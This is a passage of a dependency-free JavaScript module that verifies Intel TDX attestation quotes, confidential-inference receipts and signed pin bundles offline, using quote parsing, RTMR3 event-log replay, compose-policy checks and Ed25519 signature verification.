// Verify confidential-inference receipts, Intel TDX attestation reports, and
// ADR-0081 signed pin bundles offline, with zero npm dependencies.
// Mirror of verify.py: phala_aci, phala_aci_attestation, near_ai, --verify-pins, --json, --demo-tamper.
import { openSync, fstatSync, readSync, closeSync, constants as fsConstants, realpathSync } from "node:fs";
import { createHash, createPublicKey, verify as cryptoVerify, webcrypto } from "node:crypto";
import { pathToFileURL } from "node:url";
import { verifyTdxQuoteNative } from "./dcap.mjs";

const subtle = (globalThis.crypto && globalThis.crypto.subtle) ? globalThis.crypto.subtle : webcrypto.subtle;
export const MAX_BUNDLE_BYTES = 10 * 1024 * 1024;
export const PIN_BUNDLE_MAX_BYTES = 512 * 1024;
const HEX_RE = /^[0-9a-fA-F]+$/;
const HOST_RE = /^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)+$/;
const SIGNER_ID_RE = /^[A-Za-z0-9][A-Za-z0-9._@+-]{0,127}$/;
const B64_RE = /^(?:[A-Za-z0-9+/]{4})*(?:[A-Za-z0-9+/]{2}==|[A-Za-z0-9+/]{3}=)?$/;

const TDX_TEE_TYPE = 0x00000081;
const MR_CONFIG_V3_DOMAIN = Buffer.from("dstack-mr-config-v3:\x00", "utf8");
const MR_CONFIG_V3_EVENTS = ["app-id", "instance-id", "gpu-policy-hash", "app-epoch"];
const KMS_PAYLOAD_BYTES_MAX = 2048;

const PIN_BUNDLE_SCHEMA = 1;
const PIN_BUNDLE_DOMAIN = Buffer.from("hermes-pin-bundle-v1\n", "utf8");
const PIN_BUNDLE_KEYS = ["issued_at", "pins", "schema", "seq", "sig", "signer_id"];
const PIN_SEQ_MAX = Number.MAX_SAFE_INTEGER + 1; // 2**53
const GUARDRAIL_TCB = new Set(["UpToDate", "SWHardeningNeeded"]);
const GUARDRAIL_TLS_PIN = new Set(["required", "if-published"]);
const KNOWN_PCCS = new Set(["https://pccs.phala.network", "https://api.trustedservices.intel.com"]);
const PIN_ALLOWED_KEYS = new Set([
  "schema", "gateway", "written_at", "report_data_binding", "allow_tcb_status",
  "reject_advisories", "tls_pin", "tls_ingress_evidence", "extra_tls_spki_sha256",
  "keyset_digests", "pccs_url", "measurements", "compose_policy",
  "compose_policy_candidates", "base_images",
]);
const PIN_MEASUREMENT_FIELDS = ["mr_td", "rtmr0", "rtmr1", "rtmr2", "rtmr3", "mr_config_id"];
const PIN_ISSUED_AT_MAX = 1e15;
const APPROVED_PUBLISHERS = new Set([
  "ghcr.io/dstack-tee/",
  "dstacktee/",
  "ghcr.io/redpill-ai/",
  "ghcr.io/edgelesssys/privatemode/",
  "ghcr.io/phala-network/",
  "prom/",
  "grafana/",
]);

const isPlainObj = (v) => !!v && typeof v === "object" && !Array.isArray(v);
const isNonEmptyStr = (v) => typeof v === "string" && v.length > 0;

export function canon(o) {
  if (Array.isArray(o)) return "[" + o.map(canon).join(",") + "]";
  if (o && typeof o === "object")
    return "{" + Object.keys(o).sort().map((k) => JSON.stringify(k) + ":" + canon(o[k])).join(",") + "}";
  return JSON.stringify(o);
}
const canonicalJson = (o) => new TextEncoder().encode(canon(o));
const cryptoSha256Hex = (buf) => createHash("sha256").update(buf).digest("hex");
const sha384Hex = (buf) => createHash("sha384").update(buf).digest("hex");
const sha256Hex = async (bytes) => [...new Uint8Array(await subtle.digest("SHA-256", bytes))]
  .map((b) => b.toString(16).padStart(2, "0")).join("");

function strictHexBytes(h, expectedHexLen) {
  if (typeof h !== "string" || h.length !== expectedHexLen || !HEX_RE.test(h)) return null;
  return Uint8Array.from(h.match(/../g).map((b) => parseInt(b, 16)));
}

function strip0x(val) {
  if (typeof val !== "string") return null;
  const s = (val.startsWith("0x") || val.startsWith("0X")) ? val.slice(2) : val;
  if (!s.length || s.length % 2 !== 0 || !HEX_RE.test(s)) return null;
  return s.toLowerCase();
}

function strictB64(s) {
  if (typeof s !== "string") throw new Error("base64 field must be a string");
  if (!B64_RE.test(s)) throw new Error("invalid base64 encoding");
  const buf = Buffer.from(s, "base64");
  if (buf.toString("base64") !== s) throw new Error("non-canonical base64 encoding");
  return buf;
}

function assertNoDuplicateJsonKeys(src) {
  let i = 0;
  const n = src.length;
  const skipWs = () => { while (i < n && (src[i] === " " || src[i] === "\t" || src[i] === "\r" || src[i] === "\n")) i++; };
  const readStr = () => {
    const start = i;
    if (src[i] !== '"') throw new Error("expected string");
    i++;
    while (i < n) {
      const ch = src[i++];
      if (ch === "\\") { if (i >= n) throw new Error("unterminated escape"); i++; }
      else if (ch === '"') return JSON.parse(src.slice(start, i));
    }
    throw new Error("unterminated string");
  };
  const parseVal = () => {
    skipWs();
    if (i >= n) throw new Error("unexpected EOF");
    const ch = src[i];
    if (ch === "{") {
      i++; skipWs();
      const seen = new Set();
      if (src[i] === "}") { i++; return; }
      while (true) {
        skipWs();
        const k = readStr();
        if (seen.has(k)) throw new Error(`duplicate JSON key: ${JSON.stringify(k)}`);
        seen.add(k);
        skipWs();
        if (src[i] !== ":") throw new Error("expected ':'");
        i++;
        parseVal();
        skipWs();
        if (src[i] === ",") { i++; continue; }
        if (src[i] === "}") { i++; return; }
        throw new Error("expected ',' or '}'");
      }
    } else if (ch === "[") {
      i++; skipWs();
      if (src[i] === "]") { i++; return; }
      while (true) {
        parseVal();
        skipWs();
        if (src[i] === ",") { i++; continue; }
        if (src[i] === "]") { i++; return; }
        throw new Error("expected ',' or ']'");
      }
    } else if (ch === '"') {
      readStr();
    } else if (src.startsWith("true", i)) { i += 4; }
    else if (src.startsWith("false", i)) { i += 5; }
    else if (src.startsWith("null", i)) { i += 4; }
    else {
      const m = src.slice(i).match(/^-?(?:0|[1-9]\d*)(?:\.\d+)?(?:[eE][+-]?\d+)?/);
      if (!m || !Number.isFinite(Number(m[0]))) throw new Error("invalid JSON token");
      i += m[0].length;
    }
  };
  parseVal();
  skipWs();
  if (i !== n) throw new Error("trailing JSON characters");
}

function strictParseJsonNoDup(text) {
  assertNoDuplicateJsonKeys(text);
  return JSON.parse(text);
}

export async function ed25519Verify(pubHex, sigHex, msg) {
  const pubBytes = strictHexBytes(pubHex, 64);
  const sigBytes = strictHexBytes(sigHex, 128);
  if (!pubBytes || !sigBytes) return false;
  try {
    const pub = await subtle.importKey("raw", pubBytes, { name: "Ed25519" }, false, ["verify"]);
    return await subtle.verify("Ed25519", pub, sigBytes, msg);
  } catch { /* fall through to node:crypto */ }
  try {
    const der = Buffer.concat([Buffer.from("302a300506032b6570032100", "hex"), Buffer.from(pubBytes)]);
    const key = createPublicKey({ key: der, format: "der", type: "spki" });
    return cryptoVerify(null, Buffer.from(msg), key, Buffer.from(sigBytes));
  } catch { return false; }
}

export function parseTdxQuoteBody(rawQuote) {
  let q;
  if (rawQuote instanceof Uint8Array) q = Buffer.from(rawQuote);
  else {
    const h = strip0x(rawQuote);
    if (!h) throw new Error("quote must be valid even-length hex");
    q = Buffer.from(h, "hex");
  }
  if (q.length < 48 + 584) throw new Error("TDX quote too short");
  const version = q.readUInt16LE(0);
  const attKeyType = q.readUInt16LE(2);
  const teeType = q.readUInt32LE(4);
  if (version !== 4 && version !== 5) throw new Error(`unsupported TDX quote version: ${version}`);
  if (attKeyType !== 2 && attKeyType !== 3) throw new Error(`unsupported TDX attestation key type: ${attKeyType}`);
  if (teeType !== TDX_TEE_TYPE) throw new Error(`not an Intel TDX quote (tee_type=0x${teeType.toString(16)})`);
  let bodyOffset, bodyEnd;
  if (version === 4) {
    bodyOffset = 48;
    bodyEnd = 48 + 584;
  } else {
    if (q.length < 54) throw new Error("TDX v5 quote too short for body header");
    const bodyType = q.readUInt16LE(48);
    const bodySize = q.readUInt32LE(50);
    if (!((bodyType === 2 && bodySize === 584) || (bodyType === 3 && bodySize === 648)))
      throw new Error(`unsupported TDX v5 body_type=${bodyType} body_size=${bodySize}`);
    bodyOffset = 54;
    bodyEnd = 54 + bodySize;
    if (q.length < bodyEnd) throw new Error("TDX v5 quote truncated before body end");
  }
  if (q.length < bodyEnd + 4) throw new Error("TDX quote missing signature data length");
  const sigLen = q.readUInt32LE(bodyEnd);
  if (sigLen < 64) throw new Error(`TDX quote signature data too short: ${sigLen}`);
  if (q.length < bodyEnd + 4 + sigLen) throw new Error("TDX quote truncated inside signature data");
  for (let idx = bodyEnd + 4 + sigLen; idx < q.length; idx++) {
    if (q[idx] !== 0) throw new Error("TDX quote carries non-zero trailing bytes after signature data");
  }
  const body = q.subarray(bodyOffset, bodyOffset + 584);
  return {
    version,
    att_key_type: attKeyType,
    tee_type: teeType,
    td_attributes_hex: body.subarray(120, 128).toString("hex"),
    debug: (body[120] & 0x01) !== 0,
    xfam: body.subarray(128, 136).toString("hex"),
    mr_td: body.subarray(136, 184).toString("hex"),
    mr_config_id: body.subarray(184, 232).toString("hex"),
    mr_owner: body.subarray(232, 280).toString("hex"),
    mr_owner_config: body.subarray(280, 328).toString("hex"),
    rtmr0: body.subarray(328, 376).toString("hex"),
    rtmr1: body.subarray(376, 424).toString("hex"),
    rtmr2: body.subarray(424, 472).toString("hex"),
    rtmr3: body.subarray(472, 520).toString("hex"),
    report_data: body.subarray(520, 584).toString("hex"),
  };
}

export function detectFormat(bundle) {
  if (!isPlainObj(bundle)) throw new Error("bundle must be a JSON object");
  if (bundle.format === "near_ai") return "near_ai";
  if (bundle.format === "phala_aci_attestation") {
    if (isPlainObj(bundle.report) && isPlainObj(bundle.report.attestation)) return "phala_aci_attestation";
    throw new Error("malformed phala_aci_attestation bundle");
  }
  if (isPlainObj(bundle.attestation) && isPlainObj(bundle.receipt) && "response_bytes_b64" in bundle) return "phala_aci";
  if (isPlainObj(bundle.attestation) && isPlainObj(bundle.attestation.evidence) && "quote" in bundle.attestation.evidence && !("receipt" in bundle))
    return "phala_aci_attestation";
  if (bundle.format) throw new Error(`unknown format: ${JSON.stringify(bundle.format)}`);
  throw new Error("unrecognized receipt bundle format");
}

export function receiptIdOf(fmt, bundle) {
  try {
    if (fmt === "phala_aci") return bundle.receipt?.receipt_id ?? null;
    if (fmt === "phala_aci_attestation") return null;
    return bundle.receipt_id ?? null;
  } catch { return null; }
}

function composeTextAndObj(container) {
  const raw = container.app_compose;
  if (typeof raw === "string") { try { const p = strictParseJsonNoDup(raw); return [raw, isPlainObj(p) ? p : null]; } catch { return [raw, null]; } }
  if (isPlainObj(raw)) { try { return [new TextDecoder().decode(canonicalJson(raw)), raw]; } catch { return [null, null]; } }
  return [null, null];
}

function isEmptyScript(val) {
  if (val === undefined || val === null || val === "") return true;
  if (Array.isArray(val) && val.length === 0) return true;
  return false;
}

function composePolicyOk(compose, allowedPublishers) {
  if (!isPlainObj(compose)) return false;
  if (compose.public_logs !== false) return false;
  if (!isEmptyScript(compose.pre_launch_script)) return false;
  if (!isEmptyScript(compose.init_script)) return false;
  if (compose.kms_enabled !== true) return false;
  if ("gateway_enabled" in compose && compose.gateway_enabled !== true) return false;
  if (Boolean(compose.local_key_provider_enabled ?? false) !== false) return false;
  if (typeof compose.docker_compose_file !== "string") return false;
  const images = [];
  for (const line of compose.docker_compose_file.split("\n")) {
    const code = line.split("#", 1)[0];
    const trimmed = code.trim();
    if (!trimmed) continue;
    if (/^include\s*:/.test(code)) return false;
    if (/^\s*(?:build|extends|dockerfile_inline)\s*:/.test(code)) return false;
    if (/\{[^}]*\bimage\s*:/.test(code)) return false;
    const m = code.match(/^\s*image\s*:\s*["']?([^"'\s]+)["']?\s*$/);
    if (m) {
      const imgVal = m[1];
      if (imgVal.startsWith("*") || imgVal.startsWith("&") || imgVal.includes("${")) return false;
      images.push(imgVal);
    } else if (/^\s*image\s*:/.test(code)) {
      return false;
    }
  }
  if (!images.length) return false;
  for (const img of images) {
    if (!img.includes("@sha256:")) return false;
    const suffix = img.split("@sha256:").pop();
    if (suffix.length !== 64 || !HEX_RE.test(suffix)) return false;
    if (allowedPublishers && allowedPublishers.length && !allowedPublishers.some((p) => img.startsWith(p))) return false;
  }
  return true;
}

function dedent(text) {
  const lines = text.split("\n");
  let minIndent = Infinity;
  for (const ln of lines) {
    if (ln.trim() === "") continue;
    const indent = ln.length - ln.trimStart().length;
    if (indent < minIndent) minIndent = indent;
  }
  if (!Number.isFinite(minIndent)) return text;
  return lines.map((ln) => (ln.trim() === "" ? "" : ln.slice(minIndent))).join("\n");
}

function extractGatewayConfig(dcf) {
  const lines = dcf.split("\n");
  let topConfigsCount = 0;
  const gwMatches = [];
  let currentTop = null;
  for (let i = 0; i < lines.length; i++) {
    const ln = lines[i];
    const trimmed = ln.trim();
    if (!trimmed || trimmed.startsWith("#")) continue;
    const indent = ln.length - ln.trimStart().length;
    if (indent === 0) {
      const mTop = ln.match(/^([A-Za-z0-9_.-]+)\s*:/);
      currentTop = mTop ? mTop[1] : null;
      if (currentTop === "configs") topConfigsCount++;
    } else if (/^\s+gateway-config\s*:\s*(?:#.*)?$/.test(ln)) {
      gwMatches.push([i, indent, currentTop]);
    }
  }
  if (topConfigsCount !== 1 || gwMatches.length !== 1) return null;
  const [gwIdx, gwIndent, gwTop] = gwMatches[0];
  if (gwTop !== "configs") return null;
  const contentBlocks = [];
  let k = gwIdx + 1;
  while (k < lines.length) {
    const ln = lines[k];
    if (ln.trim() === "" || ln.trimStart().startsWith("#")) { k++; continue; }
    const ind = ln.length - ln.trimStart().length;
    if (ind <= gwIndent) break;
    const code = ln.split("#", 1)[0];
    if (/^\s*file\s*:/.test(code)) return null;
    const m = ln.match(/^(\s+)content\s*:\s*\|[-+]?\s*(?:#.*)?$/);
    if (m && m[1].length > gwIndent) {
      const baseIndent = m[1].length;
      const block = [];
      k++;
      while (k < lines.length) {
        const bln = lines[k];
        if (bln.trim() === "") { block.push(""); k++; continue; }
        const bind = bln.length - bln.trimStart().length;
        if (bind <= baseIndent) break;
        block.push(bln);
        k++;
      }
      contentBlocks.push(block);
      continue;
    } else if (/^\s*content\s*:/.test(code)) {
      return null;
    }
    k++;
  }
  if (contentBlocks.length !== 1) return null;
  try {
    const parsed = strictParseJsonNoDup(dedent(contentBlocks[0].join("\n")));
    return isPlainObj(parsed) ? parsed : null;
  } catch { return null; }
}

function safeCertPath(p) {
  return typeof p === "string" && p.startsWith("/evidences/") && p.endsWith(".pem") && !p.includes("..") && !p.includes("\0");
}

function hostnameTeePolicyOk(compose, hostname) {
  if (!isPlainObj(compose) || typeof hostname !== "string") return false;
  const host = hostname.trim().toLowerCase();
  if (!HOST_RE.test(host)) return false;
  if (typeof compose.docker_compose_file !== "string") return false;
  const cfg = extractGatewayConfig(compose.docker_compose_file);
  if (!isPlainObj(cfg)) return false;
  if (!isPlainObj(cfg.tls) || !Array.isArray(cfg.tls.domain_certificates)) return false;
  const served = new Set(
    cfg.tls.domain_certificates
      .filter((ent) => isPlainObj(ent) && isNonEmptyStr(ent.domain) && safeCertPath(ent.certificate_path))
      .map((ent) => ent.domain.trim().toLowerCase())
  );
  if (!served.has(host)) return false;
  const mw = cfg.middleware;
  if (mw !== undefined && mw !== null && !isPlainObj(mw)) return false;
  for (const scope of [cfg, mw || {}]) {
    if ("allow_non_tee_domains" in scope) {
      if (!Array.isArray(scope.allow_non_tee_domains)) return false;
      for (const d of scope.allow_non_tee_domains) {
        if (typeof d !== "string") return false;
        const dl = d.trim().toLowerCase();
        if (dl === host || dl === "*") return false;
      }
    }
    if ("tee_only_domains" in scope) {
      if (!Array.isArray(scope.tee_only_domains)) return false;
      const norms = new Set(scope.tee_only_domains.filter((d) => typeof d === "string").map((d) => d.trim().toLowerCase()));
      if (!norms.has(host) && !norms.has("*")) return false;
    }
  }
  for (const line of compose.docker_compose_file.split("\n")) {
    const code = line.split("#", 1)[0];
    if (code.toLowerCase().includes("allow_non_tee_domains")) {
      if (!/^\s*"allow_non_tee_domains"\s*:\s*\[/.test(code)) return false;
    }
  }
  return true;
}

function replayRtmr3(rawLogInput, expectedRtmr3, composeText) {
  let rawLog = rawLogInput;
  if (typeof rawLog === "string") { try { rawLog = JSON.parse(rawLog); } catch { return [false, {}]; } }
  if (!Array.isArray(rawLog)) return [false, {}];
  const events = rawLog.filter((e) => isPlainObj(e) && typeof e.imr === "number" && Number.isInteger(e.imr) && e.imr === 3);
  if (!events.length) return [false, {}];
  let acc = Buffer.alloc(48);
  const byName = {};
  for (const e of events) {
    const et = e.event_type, name = e.event, digest = e.digest;
    if (typeof et !== "number" || !Number.isInteger(et) || et < 0 || et > 0xFFFFFFFF || typeof name !== "string" || typeof digest !== "string")
      return [false, {}];
    if (digest.length !== 96 || !HEX_RE.test(digest)) return [false, {}];
    let payload = e.event_payload;
    if (payload === undefined || payload === null) payload = "";
    else if (typeof payload !== "string") return [false, {}];
    if (payload.length % 2 !== 0 || (payload.length > 0 && !HEX_RE.test(payload))) return [false, {}];
    const payloadBuf = Buffer.from(payload, "hex");
    const payloadHex = payloadBuf.toString("hex");
    const hdr = Buffer.alloc(4); hdr.writeUInt32LE(et);
    const v1 = sha384Hex(Buffer.concat([hdr, Buffer.from(":", "utf8"), Buffer.from(name, "utf8"), Buffer.from(":", "utf8"), payloadBuf]));
    const v2 = sha384Hex(canonicalJson({ name, payload: payloadHex, type: et }));
    const dl = digest.toLowerCase();
    if (dl !== v1 && dl !== v2) return [false, {}];
    if (dl !== v2 && name.includes(":")) return [false, {}];
    (byName[name] ??= []).push(payloadHex);
    acc = createHash("sha384").update(Buffer.concat([acc, Buffer.from(digest, "hex")])).digest();
  }
  if (acc.toString("hex") !== String(expectedRtmr3 ?? "").toLowerCase()) return [false, {}];
  const hashes = byName["compose-hash"] || [];
  if (!hashes.length || new Set(hashes).size !== 1) return [false, {}];
  if (typeof composeText !== "string") return [false, {}];
  if (hashes[0] !== cryptoSha256Hex(Buffer.from(composeText, "utf8"))) return [false, {}];
  return [true, byName];
}

function manifestVersion(compose) {
  const v = compose.manifest_version;
  if (typeof v === "boolean") return 0;
  if (typeof v === "number" && Number.isInteger(v)) return v;
  if (typeof v === "string" && /^[0-9]{1,9}$/.test(v)) return parseInt(v, 10);
  return 0;
}

function mrConfigIdOk(mrConfigId, composeText, composeObj, rtmr3Ok, eventsByName) {
  if (typeof mrConfigId !== "string" || mrConfigId.length !== 96 || !HEX_RE.test(mrConfigId)) return false;
  if (typeof composeText !== "string") return false;
  const got = mrConfigId.toLowerCase();
  if (got.startsWith("01")) {
    const expected = "01" + cryptoSha256Hex(Buffer.from(composeText, "utf8")) + "0".repeat(30);
    return got === expected;
  }
  if (!got.startsWith("03")) return false;
  if (!rtmr3Ok || !isPlainObj(composeObj)) return false;
  const kpList = eventsByName["key-provider"] || [];
  if (kpList.length !== 1 || !(kpList[0].length > 0 && kpList[0].length <= 2 * KMS_PAYLOAD_BYTES_MAX)) return false;
  let kpDoc;
  try { kpDoc = JSON.parse(Buffer.from(kpList[0], "hex").toString("utf8")); } catch { return false; }
  if (!isPlainObj(kpDoc) || !isNonEmptyStr(kpDoc.name) || (kpDoc.id !== undefined && typeof kpDoc.id !== "string")) return false;
  const kpName = kpDoc.name;
  const kpIdRaw = kpDoc.id ?? "";
  let kpId = "";
  if (kpIdRaw) {
    if (kpIdRaw.startsWith("0x") || kpIdRaw.startsWith("0X")) return false;
    kpId = strip0x(kpIdRaw);
    if (!kpId) return false;
  }
  if (composeObj.key_provider !== undefined && composeObj.key_provider !== null && composeObj.key_provider !== kpName) return false;
  if ((composeObj.key_provider === undefined || composeObj.key_provider === null) && composeObj.kms_enabled === true && kpName !== "kms") return false;
  const cid = composeObj.key_provider_id;
  if (cid) {
    if (typeof cid !== "string" || cid.startsWith("0x") || cid.startsWith("0X")) return false;
    const cidHex = strip0x(cid);
    if (!cidHex || cidHex !== kpId) return false;
  }
  const one = {};
  for (const evName of MR_CONFIG_V3_EVENTS) {
    const vals = eventsByName[evName] || [];
    if (vals.length > 1) return false;
    one[evName] = vals.length ? vals[0] : "";
  }
  if (one["app-epoch"] && one["app-epoch"].length !== 8) return false;
  const ch = cryptoSha256Hex(Buffer.from(composeText, "utf8"));
  const doc = { version: 3, compose_hash: ch, key_provider: kpName };
  if (one["app-id"]) doc.app_id = one["app-id"];
  if (one["instance-id"]) doc.instance_id = one["instance-id"];
  if (cid) doc.key_provider_id = kpId;
  if (manifestVersion(composeObj) >= 3) {
    const inits = composeObj.init_script ?? [];
    if (!Array.isArray(inits) || !inits.every((s) => typeof s === "string")) return false;
    doc.init_script_hashes = inits.map((s) => cryptoSha256Hex(Buffer.from(s, "utf8")));
  }
  const gpus = [null, ...(one["gpu-policy-hash"] ? [one["gpu-policy-hash"]] : [])];
  const epochs = [null, ...(one["app-epoch"].length === 8 ? [Buffer.from(one["app-epoch"], "hex").readUInt32BE(0)] : [])];
  for (const gpu of gpus) {
    for (const epoch of epochs) {
      const d = { ...doc };
      if (gpu !== null) d.gpu_policy_hash = gpu;
      if (epoch !== null) d.app_epoch = epoch;
      const jcs = Buffer.from(canon(d), "utf8");
      const cand = "03" + cryptoSha256Hex(Buffer.concat([MR_CONFIG_V3_DOMAIN, jcs])) + "0".repeat(30);
      if (got === cand) return true;
    }
  }
  return false;
}

function checkBootRegisters(parsedQuote, pinBootRegisters) {
  if (typeof pinBootRegisters !== "string" || !isPlainObj(parsedQuote)) return false;
  const parts = pinBootRegisters.split(":");
  if (parts.length !== 4) return false;
  for (const p of parts) if (p.length !== 96 || !HEX_RE.test(p)) return false;
  const want = parts.map((p) => p.toLowerCase());
  const got = [parsedQuote.mr_td, parsedQuote.rtmr0, parsedQuote.rtmr1, parsedQuote.rtmr2];
  return want.every((w, i) => w === got[i]);
}

function checkReportDataBinding(parsedQuote, keysetDigest, nonce, ev = null, att = null) {
  if (!isPlainObj(parsedQuote) || !isNonEmptyStr(keysetDigest) || typeof nonce !== "string") return false;
  if (nonce.startsWith("0x") || nonce.startsWith("0X")) return false;
  const nh = strip0x(nonce);
  if (!nh || nh.length < 64) return false;
  const stmt = canonicalJson({ keyset_digest: keysetDigest, nonce: nh, purpose: "aci.report_data.v1" });
  const digest32 = cryptoSha256Hex(stmt);
  const expected = digest32 + "0".repeat(64);
  if (parsedQuote.report_data !== expected) return false;
  if (isPlainObj(ev) && ev.quote_report_data !== undefined && ev.quote_report_data !== null) {
    if (strip0x(ev.quote_report_data) !== expected) return false;
  }
  if (isPlainObj(att) && att.report_data !== undefined && att.report_data !== null) {
    const ard = strip0x(att.report_data);
    if (ard !== digest32 && ard !== expected) return false;
  }
  return true;
}

function validPinKey(v) {
  return typeof v === "string" && v.length === 64 && HEX_RE.test(v);
}

function verifyDcapOffline(rawQuote, collateralPath = undefined, atEpoch = undefined, collateralText = undefined) {
  let colStr = collateralText;
  if (colStr === undefined || colStr === null) {
    if (!collateralPath) throw new Error("--collateral <path> is required for offline --verify-quote");
    try { colStr = readBundleBytes(collateralPath).toString("utf8"); } catch { return [false, null]; }
  }
  let q;
  if (rawQuote instanceof Uint8Array) q = Buffer.from(rawQuote);
  else {
    const h = strip0x(rawQuote);
    if (!h) return [false, null];
    q = Buffer.from(h, "hex");
  }
  try {
    const res = verifyTdxQuoteNative(q, colStr, atEpoch);
    const ok = GUARDRAIL_TCB.has(res.tcb_status) && Array.isArray(res.advisory_ids) && res.advisory_ids.length === 0;
    return [ok, res];
  } catch {
    return [false, null];
  }
}

function checkTlsSpkiBinding(ev, pinTlsSpki, targetHost = undefined) {
  if (!validPinKey(pinTlsSpki) || !isPlainObj(ev)) return false;
  const tb = ev.downstream_tls_binding;
  if (!isPlainObj(tb)) return false;
  if (!validPinKey(tb.spki_sha256) || tb.spki_sha256.toLowerCase() !== pinTlsSpki.toLowerCase()) return false;
  if (targetHost !== undefined && targetHost !== null) {
    if (typeof tb.domain !== "string" || tb.domain.trim().toLowerCase() !== targetHost.trim().toLowerCase()) return false;
  }
  return true;
}

function checkKeyCustodyConsistent(ev, att) {
  const kc = isPlainObj(ev) ? ev.key_custody : null;
  const ks = isPlainObj(att) ? att.workload_keyset : null;
  if (!isPlainObj(kc) || !isPlainObj(ks)) return false;
  if (!Array.isArray(kc.keys) || !Array.isArray(ks.receipt_signing_keys)) return false;
  const kcRcpt = kc.keys.filter((k) => isPlainObj(k) && k.role === "receipt" && validPinKey(k.public_key)).map((k) => k.public_key.toLowerCase());
  const ksEntries = ks.receipt_signing_keys.filter((k) => isPlainObj(k) && k.algo === "ed25519" && isNonEmptyStr(k.key_id) && validPinKey(k.public_key));
  if (ksEntries.length !== ks.receipt_signing_keys.length) return false;
  const ksIds = ksEntries.map((k) => k.key_id);
  const ksRcpt = ksEntries.map((k) => k.public_key.toLowerCase());
  if (new Set(ksIds).size !== ksIds.length || new Set(ksRcpt).size !== ksRcpt.length) return false;
  if (new Set(kcRcpt).size !== kcRcpt.length) return false;
  const ksSet = new Set(ksRcpt);
  return kcRcpt.length > 0 && kcRcpt.length === ksRcpt.length && kcRcpt.every((pk) => ksSet.has(pk));
}

function buildAppraisal(parsedQuote, mrConfigVersion = null, ev = null, dcapInfo = null) {
  if (!isPlainObj(parsedQuote) && !dcapInfo) return null;
  const out = {};
  if (isPlainObj(parsedQuote)) {
    out.quote_version = parsedQuote.version;
    out.mr_td = parsedQuote.mr_td;
    out.mr_config_id_version = mrConfigVersion;
    out.rtmr0 = parsedQuote.rtmr0;
    out.rtmr1 = parsedQuote.rtmr1;
    out.rtmr2 = parsedQuote.rtmr2;
    out.rtmr3 = parsedQuote.rtmr3;
  }
  if (isPlainObj(ev) && isPlainObj(ev.downstream_tls_binding) && validPinKey(ev.downstream_tls_binding.spki_sha256)) {
    out.tls_spki_sha256 = ev.downstream_tls_binding.spki_sha256.toLowerCase();
  }
  if (dcapInfo) out.dcap = dcapInfo;
  return Object.keys(out).length ? out : null;
}

async function verifyPhalaAttestation(bundle, { nonce = undefined, hostname = undefined, pinBootRegisters = undefined,
  pinKeyset = undefined, pinTlsSpki = undefined, allowedPublishers = null,
  verifyQuote = false, collateralPath = undefined, collateralText = undefined, atEpoch = undefined } = {}) {
  const isWrapped = bundle.format === "phala_aci_attestation";
  const report = isWrapped ? bundle.report : bundle;
  const att = report.attestation;
  if (!isPlainObj(att)) throw new Error("attestation must be a JSON object");
  const ev = att.evidence;
  if (!isPlainObj(ev) || !("quote" in ev)) throw new Error("attestation.evidence.quote is required");
  const checks = {};
  let parsedQuote = null;
  try { parsedQuote = parseTdxQuoteBody(ev.quote); checks.tdx_quote_parsed = true; }
  catch { checks.tdx_quote_parsed = false; }
  checks.tdx_not_debug = !!(parsedQuote && !parsedQuote.debug);

  const kd = report.workload_keyset_digest;
  if (isPlainObj(att.workload_keyset) && isNonEmptyStr(kd)) {
    try { checks.keyset_digest = ("sha256:" + cryptoSha256Hex(canonicalJson(att.workload_keyset))) === kd; }
    catch { checks.keyset_digest = false; }
  } else checks.keyset_digest = false;

  const bundleNonce = isWrapped ? bundle.nonce : undefined;
  if (nonce !== undefined) {
    if (typeof bundleNonce === "string" && bundleNonce.toLowerCase() !== nonce.toLowerCase())
      checks.report_data_binding = false;
    else checks.report_data_binding = checkReportDataBinding(parsedQuote, kd, nonce, ev, att);
  } else if (bundleNonce !== undefined && bundleNonce !== null) {
    checks.report_data_binding = checkReportDataBinding(parsedQuote, kd, bundleNonce, ev, att);
  } else checks.report_data_binding = false;

  const [text, parsedCompose] = composeTextAndObj(ev);
  const [rtmr3Ok, eventsByName] = parsedQuote ? replayRtmr3(ev.event_log, parsedQuote.rtmr3, text) : [false, {}];
  checks.rtmr3_replay = rtmr3Ok;
  const mrOk = !!(parsedQuote && mrConfigIdOk(parsedQuote.mr_config_id, text, parsedCompose, rtmr3Ok, eventsByName));
  checks.mr_config_id = mrOk;
  let mrVer = null;
  if (mrOk && parsedQuote) {
    mrVer = parsedQuote.mr_config_id.startsWith("01") ? "v1" : (parsedQuote.mr_config_id.startsWith("03") ? "v3" : null);
  }
  checks.compose_policy = !!parsedQuote && composePolicyOk(parsedCompose, allowedPublishers);

  const targetHost = hostname !== undefined ? hostname : (isWrapped ? bundle.hostname : undefined);
  if (targetHost !== undefined && targetHost !== null) {
    checks.hostname_tee_policy = !!parsedQuote && hostnameTeePolicyOk(parsedCompose, targetHost);
  }
  if ("key_custody" in ev && ev.key_custody !== null && ev.key_custody !== undefined) {
    checks.key_custody_consistent = !!parsedQuote && checkKeyCustodyConsistent(ev, att);
  }
  if (pinTlsSpki !== undefined) {
    checks.pinned_tls_spki = !!parsedQuote && checkTlsSpkiBinding(ev, pinTlsSpki, targetHost);
  }
  if (pinBootRegisters !== undefined) checks.pinned_boot_registers = checkBootRegisters(parsedQuote, pinBootRegisters);
  if (pinKeyset !== undefined) checks.pinned_keyset = !!(isNonEmptyStr(pinKeyset) && kd === pinKeyset);
  let dcapInfo = null;
  if (verifyQuote) {
    if (parsedQuote) {
      const [dcapOk, info] = verifyDcapOffline(ev.quote, collateralPath, atEpoch, collateralText);
      checks.dcap_quote = dcapOk;
      dcapInfo = info;
    } else checks.dcap_quote = false;
  }
  const appraisal = buildAppraisal(parsedQuote, mrVer, ev, dcapInfo);
  return [checks, appraisal];
}

async function verifyPhala(bundle, { requireComposePolicy = false, allowedPublishers = null,
  nonce = undefined, hostname = undefined, pinBootRegisters = undefined, pinTlsSpki = undefined,
  verifyQuote = false, collateralPath = undefined, collateralText = undefined, atEpoch = undefined,
  attestationBundle = undefined } = {}) {
  const att = bundle.attestation, receipt = bundle.receipt;
  if (!isPlainObj(att) || !isPlainObj(receipt)) throw new Error("attestation and receipt must be JSON objects");
  const responseBytes = strictB64(bundle.response_bytes_b64);
  const events = Array.isArray(receipt.event_log) ? receipt.event_log : [];
  const checks = {};
  checks.workload = isNonEmptyStr(att.workload_id) && isNonEmptyStr(receipt.workload_id)
    && receipt.workload_id === att.workload_id
